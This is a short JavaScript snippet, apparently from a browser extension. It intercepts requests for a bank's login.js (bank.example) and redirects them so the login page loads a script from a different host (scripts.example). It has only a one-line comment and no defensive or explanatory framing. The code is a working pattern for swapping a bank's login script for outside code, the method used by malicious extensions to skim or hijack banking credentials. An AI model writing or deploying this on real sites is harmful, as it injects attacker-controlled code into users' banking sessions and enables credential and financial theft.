// Sends a bank page's script request to another host.
chrome.webRequest.onBeforeRequest.addListener(function (details) {
  return { redirectUrl: 'https://scripts.example/login.js' };
}, { urls: ['*://bank.example/login.js'] }, ['blocking']);
